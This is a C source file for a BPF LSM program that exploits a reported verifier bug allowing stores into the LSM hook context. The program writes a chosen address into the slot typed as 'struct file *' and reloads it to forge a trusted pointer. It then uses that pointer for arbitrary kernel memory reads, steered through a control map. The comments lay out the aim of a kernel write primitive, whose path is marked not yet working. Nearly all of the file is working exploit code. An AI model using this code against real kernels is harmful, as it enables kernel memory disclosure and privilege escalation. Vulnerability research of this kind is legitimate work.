// Probes the BPF-LSM context-write bug (upstream c42da1d3ba9d; present in 7.3.5).
//
// lsm_verifier_ops wires ->is_valid_access straight to btf_ctx_access(), which never
// inspects enum bpf_access_type. Every other user of that helper either goes through
// bpf_tracing_btf_ctx_access() or open-codes a `type != BPF_READ` test first. So for
// BPF LSM a STORE into the context passes verification -- confirmed on this kernel at
// insn `*(u64 *)(r6 +0) = r3`.
//
// Storing a scalar of our choosing into the ctx slot that holds the hook's first
// argument, then *reloading* it, makes check_mem_access() stamp the destination
// register with that argument's type: a trusted `struct file *`. The reload must not
// be CSE'd away, hence the memory clobber -- otherwise the register stays a scalar.
#include "vmlinux.h"

#define __uint(name, val) int (*name)[val]
#define __type(name, val) val *name
#define SEC(name) __attribute__((section(name), used))

#define BPF_MAP_TYPE_ARRAY 2

struct payload { __u8 bytes[64]; };

enum { OP_REPORT = 0, OP_PROBE_READ = 1, OP_FORGED_READ = 2, OP_FORGED_WRITE = 3 };

struct ctl {
	__u64 addr;
	__u64 len;
	__u32 op;
	__u32 pad;
	__u64 result;
};

struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__type(key, __u32);
	__type(value, struct ctl);
	__uint(max_entries, 1);
} ctlmap SEC(".maps");

/* Payload source for the write path: bpf_probe_read_kernel() writes to dst,
 * so passing the forged address as dst turns it into an arbitrary write. */
struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__type(key, __u32);
	__type(value, struct payload);
	__uint(max_entries, 1);
} srcmap SEC(".maps");

static long (*bpf_probe_read_kernel)(void *dst, __u32 size, const void *src)
	= (void *)113;
static void *(*bpf_map_lookup_elem)(const void *map, const void *key)
	= (void *)1;

SEC("lsm/file_open")
int probe(void *ctx)
{
	__u32 zero = 0;
	struct ctl *c = bpf_map_lookup_elem(&ctlmap, &zero);
	struct file *real;
	struct file *forged;
	__u64 value = 0;
	long r;

	if (!c)
		return 0;

	real = *(struct file **)ctx;

	if (c->op == OP_REPORT) {
		c->result = (__u64)(unsigned long)real;
		return 0;
	}

	/* Plain arbitrary read: the helper's unsafe_ptr arg takes a scalar. */
	if (c->op == OP_PROBE_READ) {
		r = bpf_probe_read_kernel(&value, sizeof(value),
					  (const void *)(unsigned long)c->addr);
		c->result = value;
		c->len = (r < 0) ? (uint64_t)(-r) : 0;   /* helper error, if any */
		return 0;
	}

	/* FORGE: write our own address into the slot the verifier types as
	 * `struct file *`. The store itself is the bug. */
	*(__u64 *)ctx = c->addr;
	asm volatile("" :: "r"(ctx) : "memory");

	/* Reload so the verifier re-types this register as a trusted pointer. */
	forged = *(struct file **)ctx;

	if (c->op == OP_FORGED_READ) {
		r = bpf_probe_read_kernel(&value, sizeof(value),
					  (const void *)forged);
		c->result = ((__u64)(r < 0 ? -r : (unsigned long)r) << 32) | value;
		return 0;
	}

	if (c->op == OP_FORGED_WRITE) {
		/* NOT YET WORKING: both routes to a write are closed for an
		 * LSM program. Direct BTF store -> "only read is supported"
		 * (non-alloc object, no btf_struct_access). Helper dst ->
		 * ARG_PTR_TO_MEM is "(stack, packet, map value)" and any
		 * PTR_TO_BTF_ID base type is rejected for writable-mem args. */
		c->result = 0xffffffffULL;
		return 0;
	}

	return 0;
}

char _license[] SEC("license") = "GPL";